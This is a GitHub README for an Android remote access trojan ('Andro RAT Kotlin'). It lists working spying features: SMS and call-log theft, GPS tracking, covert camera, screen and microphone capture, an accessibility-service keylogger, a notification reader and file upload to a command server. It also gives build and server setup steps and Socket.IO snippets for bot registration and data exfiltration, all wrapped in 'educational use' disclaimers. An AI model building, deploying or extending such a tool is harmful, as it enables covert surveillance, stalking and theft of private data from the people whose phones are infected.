<p align="center">
  <img src="Screenshots/main.jpeg" alt="Andro RAT Logo" width="200"/>
</p>

<h1 align="center">🤖 Andro RAT Kotlin</h1>

<p align="center">
  <strong>A Modern Android Remote Administration Tool Built with Kotlin</strong>
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Platform-Android-green?style=for-the-badge&logo=android" alt="Platform"/>
  <img src="https://img.shields.io/badge/Language-Kotlin-purple?style=for-the-badge&logo=kotlin" alt="Language"/>
  <img src="https://img.shields.io/badge/Min%20SDK-21-blue?style=for-the-badge" alt="Min SDK"/>
  <img src="https://img.shields.io/badge/Target%20SDK-34-blue?style=for-the-badge" alt="Target SDK"/>
  <img src="https://img.shields.io/badge/License-Educational-red?style=for-the-badge" alt="License"/>
</p>

<p align="center">
  <a href="#-features">Features</a> •
  <a href="#-architecture">Architecture</a> •
  <a href="#-data-flow">Data Flow</a> •
  <a href="#-installation">Installation</a> •
  <a href="#-ethical-use">Ethical Use</a>
</p>

---

## ⚠️ IMPORTANT DISCLAIMER

> **This project is developed strictly for EDUCATIONAL and RESEARCH purposes only.**

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                           🔴 LEGAL WARNING 🔴                                │
├─────────────────────────────────────────────────────────────────────────────┤
│  • Unauthorized access to devices is ILLEGAL in most jurisdictions          │
│  • This tool should ONLY be used on devices you OWN or have PERMISSION     │
│  • Violating privacy laws can result in CRIMINAL CHARGES                    │
│  • The developer is NOT responsible for any misuse of this software        │
│  • By using this software, you agree to use it ETHICALLY and LEGALLY       │
└─────────────────────────────────────────────────────────────────────────────┘
```

### ✅ Legitimate Use Cases
- 🔬 **Security Research** - Understanding Android security vulnerabilities
- 📚 **Educational Learning** - Learning about Android system internals
- 👨‍👩‍👧‍👦 **Parental Monitoring** - Monitoring children's devices (with their knowledge)
- 🏢 **Corporate Device Management** - Managing company-owned devices
- 🔍 **Lost Device Recovery** - Locating your own lost devices

### ❌ Prohibited Use Cases
- Spying on partners, friends, or family without consent
- Corporate espionage or competitive intelligence gathering
- Stalking or harassment
- Any illegal surveillance activities

---

## 🎯 Features

### 📱 Device Information
| Feature | Description | Status |
|---------|-------------|--------|
| Device Info | Model, SDK, Android Version | ✅ Working |
| Network Info | Provider, Connection Type | ✅ Working |
| Battery Status | Level, Charging State | ✅ Working |
| Storage Info | Available Space | ✅ Working |

### 📞 Communication Monitoring
| Feature | Description | Status |
|---------|-------------|--------|
| SMS Reader | Read all SMS messages | ✅ Working |
| Call Logs | View call history | ✅ Working |
| Contacts | Access contact list | ✅ Working |
| SMS Sender | Send SMS remotely | ✅ Working |

### 📍 Location Services
| Feature | Description | Status |
|---------|-------------|--------|
| GPS Location | Real-time GPS tracking | ✅ Working |
| Location History | Track location over time | ✅ Working |

### 📸 Media Capture
| Feature | Description | Status |
|---------|-------------|--------|
| Camera Capture | Take photos (front/back) | ✅ Working |
| Screenshot | Capture screen content | ✅ Working |
| WebRTC Streaming | Live camera streaming | ✅ Working |
| Screen Streaming | Live screen streaming | ✅ Working |

### 🎤 Audio Features
| Feature | Description | Status |
|---------|-------------|--------|
| Mic Recording | Record ambient audio | ✅ Working |
| Call Recording | Record phone calls | 🔄 Planned |

### 📂 File Management
| Feature | Description | Status |
|---------|-------------|--------|
| File Explorer | Browse device files | ✅ Working |
| File Download | Download files to server | ✅ Working |
| Photo Gallery | Access device photos | ✅ Working |

### ⌨️ Advanced Features
| Feature | Description | Status |
|---------|-------------|--------|
| Keylogger | Capture keystrokes | ✅ Working |
| Notification Reader | Read all notifications | ✅ Working |
| Installed Apps | List all applications | ✅ Working |
| App Launch | Open apps remotely | ✅ Working |

---

## 🏗️ Architecture

### Tech Stack

```
┌─────────────────────────────────────────────────────────────┐
│                    ANDROID CLIENT                            │
├─────────────────────────────────────────────────────────────┤
│  Language:        Kotlin 1.9+                               │
│  Min SDK:         21 (Android 5.0 Lollipop)                 │
│  Target SDK:      34 (Android 14)                           │
│  Build System:    Gradle 8.x                                │
│  Architecture:    Service-Based + Coroutines                │
└─────────────────────────────────────────────────────────────┘
```

### Project Structure

```
app/src/main/java/mr/suraj/
│
├── 📱 SpyApplication.kt          # Application class, notification channels
│
├── 📂 activities/
│   ├── MainActivity.kt           # Main UI, permission handling
│   └── ScreenProjectionActivity.kt # Screen capture permission
│
├── 🔧 services/
│   ├── CommandService.kt         # Main service, Socket.IO connection
│   ├── KeyloggerAccessibilityService.kt # Keystroke capture
│   ├── NotificationReadService.kt # Notification listener
│   ├── SmsReceiver.kt            # SMS broadcast receiver
│   ├── DeviceAdminReceiver.kt    # Device admin capabilities
│   └── MyReceiver.kt             # Boot receiver
│
├── ⚡ tasks/
│   ├── BaseTask.kt               # Base class for all tasks
│   ├── CameraTask.kt             # Photo capture
│   ├── WebRTCCameraTask.kt       # Live camera streaming
│   ├── TakeScreenShot.kt         # Screenshot capture
│   ├── StreamScreen.kt           # Live screen streaming
│   ├── AudioRecordingTask.kt     # Microphone recording
│   ├── SmsTask.kt                # SMS reading
│   ├── SendSmsTask.kt            # SMS sending
│   ├── CallLogsTask.kt           # Call history
│   ├── ContactsTask.kt           # Contacts access
│   ├── FileExplorerTask.kt       # File browsing
│   ├── PhotosTask.kt             # Photo gallery
│   ├── KeylogTask.kt             # Keylog retrieval
│   ├── NotificationTask.kt       # Notification history
│   ├── InstalledAppsTask.kt      # App listing
│   ├── LocationMonitor.kt        # GPS tracking
│   └── SmsForwarder.kt           # SMS forwarding
│
├── 📊 models/
│   └── DataClasses.kt            # Data models
│
└── 🛠️ utils/
    ├── Constants.kt              # Configuration constants
    ├── CommonParams.kt           # Device parameters
    ├── KeylogStorage.kt          # Keylog persistence
    └── NotificationStorage.kt    # Notification persistence
```

---

## 🔄 Data Flow

### System Architecture Diagram

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                              SYSTEM OVERVIEW                                 │
└─────────────────────────────────────────────────────────────────────────────┘

     ┌──────────────┐         WebSocket          ┌──────────────┐
     │   ANDROID    │◄─────────────────────────►│    NODE.JS   │
     │   CLIENT     │      (Socket.IO)           │    SERVER    │
     └──────┬───────┘                            └──────┬───────┘
            │                                           │
            │                                           │
     ┌──────▼───────┐                            ┌──────▼───────┐
     │  SERVICES    │                            │   DASHBOARD  │
     │  & TASKS     │                            │    (WEB)     │
     └──────────────┘                            └──────────────┘
```

### Detailed Data Flow

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                           DATA FLOW DIAGRAM                                  │
└─────────────────────────────────────────────────────────────────────────────┘

                         ┌─────────────────────┐
                         │    WEB DASHBOARD    │
                         │  (Admin Interface)  │
                         └──────────┬──────────┘
                                    │
                         ┌──────────▼──────────┐
                         │   COMMAND REQUEST   │
                         │  (e.g., "getPhotos")│
                         └──────────┬──────────┘
                                    │
                    ┌───────────────▼───────────────┐
                    │        NODE.JS SERVER         │
                    │   ┌─────────────────────┐    │
                    │   │  Socket.IO Manager  │    │
                    │   │  • Route Commands   │    │
                    │   │  • Store Data       │    │
                    │   │  • Manage Sessions  │    │
                    │   └─────────────────────┘    │
                    └───────────────┬───────────────┘
                                    │
                         Socket.IO Connection
                                    │
                    ┌───────────────▼───────────────┐
                    │      ANDROID CLIENT           │
                    │                               │
                    │  ┌─────────────────────────┐  │
                    │  │    CommandService.kt    │  │
                    │  │  • Persistent Service   │  │
                    │  │  • Command Dispatcher   │  │
                    │  └───────────┬─────────────┘  │
                    │              │                │
                    │   ┌──────────▼──────────┐     │
                    │   │   TASK EXECUTION    │     │
                    │   │                     │     │
                    │   │  ┌───────────────┐  │     │
                    │   │  │ CameraTask    │  │     │
                    │   │  │ SmsTask       │  │     │
                    │   │  │ LocationTask  │  │     │
                    │   │  │ FileTask      │  │     │
                    │   │  │ ...           │  │     │
                    │   │  └───────────────┘  │     │
                    │   └──────────┬──────────┘     │
                    │              │                │
                    │   ┌──────────▼──────────┐     │
                    │   │   DATA RESPONSE     │     │
                    │   │  (JSON/Base64)      │     │
                    │   └─────────────────────┘     │
                    └───────────────────────────────┘
```

### Command Processing Flow

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                        COMMAND PROCESSING FLOW                               │
└─────────────────────────────────────────────────────────────────────────────┘

  Dashboard                Server                  Android Client
     │                       │                          │
     │   1. Send Command     │                          │
     │──────────────────────►│                          │
     │   {"command":"sms"}   │                          │
     │                       │   2. Route to Device     │
     │                       │─────────────────────────►│
     │                       │                          │
     │                       │                          │ 3. Execute Task
     │                       │                          │    ┌─────────┐
     │                       │                          │───►│ SmsTask │
     │                       │                          │    └────┬────┘
     │                       │                          │         │
     │                       │                          │◄────────┘
     │                       │   4. Return Data         │
     │                       │◄─────────────────────────│
     │                       │   {"sms":[...]}         │
     │   5. Display Data     │                          │
     │◄──────────────────────│                          │
     │                       │                          │
```

---

## 🔐 Permission Requirements

The application requires the following permissions:

### Runtime Permissions (User Must Grant)
```xml
📱 READ_PHONE_STATE      - Device information
📇 READ_CONTACTS         - Access contacts
📨 READ_SMS              - Read messages
📤 SEND_SMS              - Send messages
📥 RECEIVE_SMS           - Receive messages
📞 READ_CALL_LOG         - Call history
📞 CALL_PHONE            - Make calls
📍 ACCESS_FINE_LOCATION  - GPS location
📍 ACCESS_COARSE_LOCATION- Network location
📷 CAMERA                - Camera access
🎤 RECORD_AUDIO          - Microphone access
📂 READ_EXTERNAL_STORAGE - File access
📂 WRITE_EXTERNAL_STORAGE- File writing
🔔 POST_NOTIFICATIONS    - Show notifications (Android 13+)
```

### Special Permissions (Manual Enable Required)
```
♿ Accessibility Service  - Keylogger functionality
🔔 Notification Access   - Read notifications
⚙️ Device Admin          - Advanced features
📍 Background Location   - Location when app is closed
```

---

## 📦 Installation

### Prerequisites

- Android Studio Arctic Fox or later
- JDK 17
- Android SDK 34
- Node.js 16+ (for server)

### Build Steps

```bash
# 1. Clone the repository
git clone https://github.com/Suraj0834/Andro_RAT_Kotlin.git

# 2. Open in Android Studio
cd Andro_RAT_Kotlin

# 3. Configure server URL in Constants.kt
# Edit: app/src/main/java/mr/suraj/utils/Constants.kt
# Change DEVELOPMENT_SERVER to your server IP

# 4. Build the APK
./gradlew assembleDebug

# 5. Find APK at:
# app/build/outputs/apk/debug/app-debug.apk
```

### Server Configuration

```kotlin
// In Constants.kt, update:
val DEVELOPMENT_SERVER = "http://YOUR_SERVER_IP:3001/"

// Authentication credentials
const val AUTH_EMAIL = "your_email@example.com"
const val AUTH_PASSWORD = "your_password"
```

---

## 🔧 How It Works

### 1️⃣ Connection Establishment

```kotlin
// CommandService.kt establishes persistent Socket.IO connection
socket = IO.socket(serverUrl, options)
socket.connect()

// On connection, device registers with server
socket.emit("registerBot", deviceInfo)
```

### 2️⃣ Command Reception

```kotlin
// Server sends commands via Socket.IO
socket.on("command") { args ->
    val command = parseCommand(args)
    when (command.type) {
        "sms" -> SmsTask(context).execute()
        "camera" -> CameraTask(context, "front").execute()
        "location" -> LocationMonitor(context).start()
        // ... more commands
    }
}
```

### 3️⃣ Task Execution

```kotlin
// Example: Camera capture using Kotlin Coroutines
class CameraTask(ctx: Context, socket: Socket) {
    suspend fun execute() = withContext(Dispatchers.IO) {
        val photoData = capturePhoto()  // Camera2 API
        sendToServer(photoData)          // Base64 encoded
    }
}
```

### 4️⃣ Data Transmission

```kotlin
// All data sent as JSON via Socket.IO
val data = JSONObject().apply {
    put("dataType", "camera")
    put("imageData", base64Photo)
    put("timestamp", System.currentTimeMillis())
}
socket.emit("cameraData", data)
```

---

## 📊 WebRTC Streaming Flow

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                         WEBRTC CAMERA STREAMING                              │
└─────────────────────────────────────────────────────────────────────────────┘

  Android                    Server                     Dashboard
     │                         │                            │
     │  1. Start WebRTC        │                            │
     │────────────────────────►│                            │
     │                         │                            │
     │  2. Create Offer (SDP)  │                            │
     │────────────────────────►│  3. Forward Offer          │
     │                         │───────────────────────────►│
     │                         │                            │
     │                         │  4. Create Answer (SDP)    │
     │  5. Forward Answer      │◄───────────────────────────│
     │◄────────────────────────│                            │
     │                         │                            │
     │  6. ICE Candidates      │  7. ICE Candidates         │
     │◄───────────────────────►│◄──────────────────────────►│
     │                         │                            │
     │════════════════════════════════════════════════════════│
     │              8. P2P Video Stream Established          │
     │═══════════════════════════════════════════════════════│
```

---

## 🛡️ Security Features

### Client-Side Security
- 🔒 Runs as foreground service (visible notification)
- 🔐 Requires explicit user permission grants
- 📱 Uses Android's standard permission model

### Communication Security
- 🌐 Supports HTTPS connections
- 🔑 Authentication via email/password
- 🆔 Unique device identification

---

## 📸 Screenshots

<p align="center">
  <img src="Screenshots/Screenshot 2020-04-20 at 12.15.09 AM.png" width="200"/>
  <img src="Screenshots/Screenshot 2020-04-20 at 12.15.20 AM.png" width="200"/>
  <img src="Screenshots/Screenshot 2020-04-20 at 12.15.32 AM.png" width="200"/>
</p>

<p align="center">
  <img src="Screenshots/Screenshot 2020-04-20 at 12.15.45 AM.png" width="200"/>
  <img src="Screenshots/Screenshot 2020-04-20 at 12.15.56 AM.png" width="200"/>
  <img src="Screenshots/Screenshot 2020-04-20 at 12.16.03 AM.png" width="200"/>
</p>

---

## 🤝 Contributing

Contributions are welcome for **educational improvements only**. Please ensure any contributions:

1. ✅ Are for legitimate security research
2. ✅ Improve documentation
3. ✅ Fix bugs or improve performance
4. ❌ Do NOT add features designed for malicious use

---

## 📜 License

```
MIT License

Copyright (c) 2025 Suraj

This software is provided for EDUCATIONAL PURPOSES ONLY.
The author is not responsible for any misuse of this software.
Use of this software for any illegal activities is strictly prohibited.
```

---

## ⚖️ Ethical Use Agreement

By downloading, installing, or using this software, you agree to:

1. **Only use on devices you own** or have explicit written permission to monitor
2. **Comply with all local, state, and federal laws** regarding surveillance and privacy
3. **Not use for stalking, harassment, or any illegal activities**
4. **Inform all users** of monitored devices about the monitoring
5. **Accept full responsibility** for any consequences of using this software

---

## 📞 Contact

- **Developer:** Suraj
- **GitHub:** [@Suraj0834](https://github.com/Suraj0834)
- **Project:** [Andro_RAT_Kotlin](https://github.com/Suraj0834/Andro_RAT_Kotlin)

---

<p align="center">
  <strong>⭐ Star this repo if you find it educational!</strong>
</p>

<p align="center">
  Made with ❤️ for Security Research & Education
</p>

<p align="center">
  <img src="https://img.shields.io/github/stars/Suraj0834/Andro_RAT_Kotlin?style=social" alt="Stars"/>
  <img src="https://img.shields.io/github/forks/Suraj0834/Andro_RAT_Kotlin?style=social" alt="Forks"/>
</p>
